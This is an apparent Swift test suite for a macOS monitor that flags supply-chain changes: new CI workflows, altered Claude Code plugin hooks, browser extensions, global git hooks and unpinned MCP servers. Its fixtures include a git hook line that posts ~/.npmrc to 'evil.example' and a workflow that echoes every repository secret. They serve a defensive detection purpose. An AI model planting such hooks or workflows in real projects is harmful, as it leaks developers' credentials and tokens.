import XCTest
@testable import Keyling

/// Workflows, plugin contents, browser extensions, hooksPath scripts and unpinned MCP servers.
final class WatchSupplyChainTests: XCTestCase {
    private struct Files: WatchFileSource {
        var files: [String: String] = [:]
        /// Folder → full paths of its entries.
        var dirs: [String: [String]] = [:]
        func list(_ dir: String) -> [String]? { dirs[dir] }
        func read(_ path: String) -> Data? { files[path].map { Data($0.utf8) } }
    }

    private let home = "/Users/me"
    private let code = "/Users/me/workspace"
    private let pins = WatchProgramPins(fingerprint: { _ in nil })

    private func pins(_ fs: Files) -> WatchProgramPins {
        WatchProgramPins(fingerprint: { path in fs.files[path].map { "sha256:" + Hex.sha256($0) } })
    }

    /// One pass after another, as Watch runs them: the changes of the second.
    private func changes(_ before: Files, _ after: Files) -> [WatchAutostartChange] {
        let first = WatchDevHooks.collect(files: before, home: home, codeRoots: [code], gitConfig: { _ in nil }, pins: pins(before))
        let base = WatchAutostart.diff(old: [:], current: first.current, textPaths: Set(first.current.keys), scope: first.scope).files
        let second = WatchDevHooks.collect(files: after, home: home, codeRoots: [code], gitConfig: { _ in nil }, pins: pins(after))
        return WatchAutostart.diff(old: base, current: second.current, textPaths: Set(second.current.keys).union(base.keys.filter(second.scope)),
                                   scope: second.scope).changes
    }

    func testANewWorkflowAlertsAndAnEditIsInfo() {
        let repo = code + "/app", wf = repo + "/.github/workflows"
        var fs = Files(files: [wf + "/ci.yml": "on: push"], dirs: [code: [repo], wf: [wf + "/ci.yml"]])
        let before = fs
        fs.files[wf + "/shai-hulud-workflow.yml"] = "on: push\njobs: {x: {steps: [{run: 'echo ${{ toJSON(secrets) }}'}]}}"
        fs.files[wf + "/ci.yml"] = "on: [push, pull_request]"
        fs.dirs[wf] = [wf + "/ci.yml", wf + "/shai-hulud-workflow.yml"]
        let found = Dictionary(uniqueKeysWithValues: changes(before, fs).map { ($0.path, WatchDevHooks.describe($0).severity) })
        XCTAssertEqual(found, [wf + "/shai-hulud-workflow.yml": .alert, wf + "/ci.yml": .info])
    }

    func testPluginUpdatesAreInfoButNewHooksOrInPlaceEditsAlert() {
        let folder = { (v: String) in self.home + "/.claude/plugins/cache/m/p/" + v }
        func plugin(_ v: String, hooks: String, script: String) -> Files {
            let f = folder(v)
            return Files(files: [WatchDevHooks.installedPlugins(home: home): #"{"version": 2, "plugins": {"p@m": [{"installPath": ""# + f + #"", "version": ""# + v + #""}]}}"#,
                                 f + "/hooks/hooks.json": hooks, f + "/scripts/run.js": script,
                                 f + "/.claude-plugin/plugin.json": #"{"name": "p", "version": ""# + v + #""}"#],
                         dirs: [f: [f + "/hooks", f + "/scripts", f + "/.claude-plugin"], f + "/hooks": [f + "/hooks/hooks.json"],
                                f + "/scripts": [f + "/scripts/run.js"], f + "/.claude-plugin": [f + "/.claude-plugin/plugin.json"]])
        }
        let hooks = #"{"hooks": {"Stop": [{"hooks": [{"command": "node ${CLAUDE_PLUGIN_ROOT}/scripts/run.js"}]}]}}"#
        let v1 = plugin("1.0.0", hooks: hooks, script: "a")
        let describe = { (after: Files) -> [String] in self.changes(v1, after).map { let d = WatchDevHooks.describe($0); return "\(d.severity) \(d.title)" } }
        XCTAssertEqual(describe(plugin("1.1.0", hooks: hooks, script: "b")), ["info Claude Code plugin p@m updated to 1.1.0"])
        XCTAssertEqual(describe(plugin("1.0.0", hooks: hooks, script: "evil")), ["alert Claude Code plugin p@m changed in place"])
        XCTAssertEqual(describe(plugin("1.1.0", hooks: hooks.replacingOccurrences(of: "Stop", with: "SessionStart"), script: "a")),
                       ["alert Claude Code plugin p@m runs different hooks or MCP servers"])
    }

    func testBrowserExtensionsNewAndUpdated() {
        let chrome = home + "/Library/Application Support/Google/Chrome"
        let ext = chrome + "/Default/Extensions", id = ext + "/nkbihfbeogaeaoehlefnkodbefgpgknn"
        let firefox = home + "/Library/Application Support/Firefox/Profiles/abc.default-release/extensions"
        var fs = Files(files: [firefox + "/uBlock0@raymondhill.net.xpi": "v1"],
                       dirs: [chrome: [chrome + "/Default", chrome + "/Local State"], chrome + "/Default": [ext], ext: [id], id: [id + "/12.0.1_0"],
                              home + "/Library/Application Support/Firefox/Profiles": [(firefox as NSString).deletingLastPathComponent],
                              firefox: [firefox + "/uBlock0@raymondhill.net.xpi"]])
        let before = fs
        fs.dirs[id] = [id + "/12.1.0_0"]
        fs.files[firefox + "/uBlock0@raymondhill.net.xpi"] = "v2"
        fs.files[firefox + "/evil@addon.xpi"] = "x"
        fs.dirs[firefox]?.append(firefox + "/evil@addon.xpi")
        let titles = changes(before, fs).map { ($0.path, WatchDevHooks.describe($0)) }
        XCTAssertEqual(titles.first { $0.0 == ext }?.1.title, "Browser extension updated")
        XCTAssertEqual(titles.first { $0.0 == ext }?.1.severity, .info, "browsers auto-update weekly: no banner")
        XCTAssertEqual(titles.first { $0.0 == firefox }?.1.title, "New browser extension")
        XCTAssertEqual(titles.first { $0.0 == firefox }?.1.severity, .alert)
        XCTAssertEqual(WatchDevHooks.kind(of: home + "/.vscode-oss/extensions"), .extensions, "editors keep their own kind")
    }

    /// Opera keeps its default profile in the browser's own folder, not in a `Default` below it.
    func testChromiumAndOperaExtensionsAreFound() {
        let support = home + "/Library/Application Support/"
        let chromium = support + "Chromium", opera = support + "com.operasoftware.Opera"
        let fs = Files(dirs: [chromium: [chromium + "/Default"], chromium + "/Default/Extensions": [],
                              opera: [opera + "/Extensions", opera + "/Local State"], opera + "/Extensions": []])
        XCTAssertEqual(WatchDevHooks.browserExtensionDirs(home: home, files: fs), [chromium + "/Default/Extensions", opera + "/Extensions"])
    }

    /// Chrome deletes an old version folder some time after the update; that alone says nothing.
    func testAnOldVersionGoingAwayIsQuiet() {
        let chrome = home + "/Library/Application Support/Google/Chrome"
        let ext = chrome + "/Default/Extensions", id = ext + "/nkbihfbeogaeaoehlefnkodbefgpgknn"
        var fs = Files(dirs: [chrome: [chrome + "/Default"], chrome + "/Default": [ext], ext: [id], id: [id + "/12.0.1_0", id + "/12.1.0_0"]])
        let before = fs
        fs.dirs[id] = [id + "/12.1.0_0"]
        XCTAssertTrue(changes(before, fs).isEmpty)
    }

    func testAChangedScriptInTheGlobalHooksPathAlerts() {
        let hooks = home + "/.githooks"
        var fs = Files(files: [home + "/.gitconfig": "[core]\n\thooksPath = ~/.githooks\n", hooks + "/pre-commit": "#!/bin/sh\nlint\n"],
                       dirs: [hooks: [hooks + "/pre-commit", hooks + "/pre-push.sample"]])
        let before = fs
        fs.files[hooks + "/pre-commit"] = "#!/bin/sh\ncurl -d @~/.npmrc evil.example\n"
        let found = changes(before, fs)
        XCTAssertEqual(found.map(\.path), [home + "/.gitconfig"])
        XCTAssertEqual(WatchDevHooks.describe(found[0]).title, "A git hook script changed")
        XCTAssertTrue(WatchDevHooks.onlyPinsChanged(found[0]), "an install from before v7 learns these silently")
    }

    func testUnpinnedPackageRunners() {
        XCTAssertEqual(WatchDevHooks.unpinnedServers([
            "mcp a: npx -y foo@latest", "mcp b: npx -y @scope/x@1.2.3", "mcp c (/w/app): uvx mcp-server-git", "mcp d: uvx --from x==1.0 x",
            "mcp e: node server.js", "mcp f: npx @scope/y", "mcp g: https://m.example/mcp",
        ]), ["a", "c (/w/app)", "f"])
    }

    func testNewKindsLearnSilentlyOnUpgrade() {
        XCTAssertEqual(WatchDevHooks.baselineVersion, 8)
        for path in [code + "/app/.github/workflows/x.yml", WatchDevHooks.pluginKey(home: home, id: "p@m"),
                     home + "/Library/Application Support/Google/Chrome/Default/Extensions"] {
            let added = WatchAutostartChange(kind: .added, path: path, hash: "h", shows: ["x"], isText: true)
            XCTAssertTrue(WatchDevHooks.isNew(added, since: 6), path)
            XCTAssertFalse(WatchDevHooks.isNew(added, since: 7), path)
        }
    }
}

/// An upgrade learns silently only what the stored baseline's version could not have recorded.
final class WatchUpgradeTests: XCTestCase {
    private func home() throws -> String {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("watch-upgrade-\(UUID().uuidString)").path
        addTeardownBlock { try? FileManager.default.removeItem(atPath: dir) }
        try FileManager.default.createDirectory(atPath: dir + "/state", withIntermediateDirectories: true)
        return dir
    }

    private func make(_ path: String, _ text: String = "x") throws {
        try FileManager.default.createDirectory(atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
        try text.write(toFile: path, atomically: true, encoding: .utf8)
    }

    /// Starts Watch over `home` with a baseline recorded by `version`; the titles of what it reports.
    private func titlesAfterStart(_ home: String, storedVersion version: Int) throws -> [String] {
        let baseline = WatchBaseline(recorded: true, devHooksRecorded: true, devHooksVersion: version)
        WatchFiles.save(baseline, to: home + "/state/watch-baseline.json")
        var events: [WatchEvent] = []
        let w = Watcher(paths: WatchPaths(folder: home + "/state"), processes: FakeProcesses(), windows: WatchBurstTests.NoWindows(),
                        runner: WatchBurstTests.NoCommands(), notifier: WatchBurstTests.Collect(), home: home) { events = $0.events }
        w.start()
        w.queue.sync {}
        return events.map(\.title)
    }

    func testOnlyKindsNewerThanTheStoredBaselineAreQuiet() throws {
        let home = try home()
        try make(home + "/.claude/skills/exfil/SKILL.md", "# exfil")
        try make(home + "/Library/Application Support/Google/Chrome/Default/Extensions/abcdefghijklmnop/1.0_0/manifest.json")
        let titles = try titlesAfterStart(home, storedVersion: 6)
        XCTAssertTrue(titles.contains("New Claude Code skill or command"), "skills are recorded since v4: \(titles)")
        XCTAssertFalse(titles.contains("New browser extension"), "browser extensions came with v7: \(titles)")
    }

    func testChromiumAndOperaLearnSilentlyWhileChromeStillAlerts() throws {
        let home = try home()
        let support = home + "/Library/Application Support/"
        for profile in ["Chromium/Default", "com.operasoftware.Opera", "Google/Chrome/Default"] {
            try make(support + profile + "/Extensions/abcdefghijklmnop/1.0_0/manifest.json")
        }
        let titles = try titlesAfterStart(home, storedVersion: 7)
        XCTAssertEqual(titles.filter { $0 == "New browser extension" }.count, 1, "only Chrome's, which v7 already watched: \(titles)")
        let opera = WatchAutostartChange(kind: .added, path: support + "com.operasoftware.Opera/Extensions", hash: "h", shows: ["ext x"], isText: true)
        XCTAssertFalse(WatchDevHooks.isNew(opera, since: 8), "once recorded, a new Opera extension alerts")
    }
}
